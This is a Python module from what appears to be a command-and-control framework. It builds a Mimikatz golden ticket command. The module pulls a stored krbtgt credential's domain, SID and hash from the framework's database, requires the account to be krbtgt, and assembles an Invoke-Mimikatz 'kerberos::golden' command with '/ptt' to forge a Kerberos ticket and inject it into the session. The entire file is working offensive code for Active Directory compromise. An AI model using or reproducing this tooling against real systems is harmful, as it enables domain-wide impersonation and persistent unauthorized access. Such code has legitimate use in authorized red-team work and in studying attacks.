import logging

from simaptic.server.core.db.base import SessionLocal
from simaptic.server.core.exceptions import ModuleValidationException
from simaptic.server.core.module_context import ModuleContext
from simaptic.server.core.module_models import ModuleResult

log = logging.getLogger(__name__)


class Module:
    @staticmethod
    def generate(context: ModuleContext) -> ModuleResult:
        params = dict(context.params)
        # if a credential ID is specified, try to parse
        cred_id = params["CredID"]
        if cred_id != "":
            with SessionLocal() as db:
                cred = context.main_menu.credentialsv2.get_by_id(db, cred_id)

                if not cred:
                    raise ModuleValidationException("CredID is invalid!")

                if cred.username != "krbtgt":
                    raise ModuleValidationException("A krbtgt account must be used")

                if cred.domain != "":
                    params["domain"] = cred.domain
                if cred.sid != "":
                    params["sid"] = cred.sid
                if cred.password != "":
                    params["krbtgt"] = cred.password

        if params["krbtgt"] == "":
            log.error("krbtgt hash not specified")

        # build the golden ticket command
        script_end = "Invoke-Mimikatz -Command '\"kerberos::golden"

        for option, values in params.items():
            if (
                option.lower() != "agent"
                and option.lower() != "credid"
                and values
                and values != ""
            ):
                script_end += " /" + str(option) + ":" + str(values)

        script_end += " /ptt\"'"

        return context.finish(script_end)
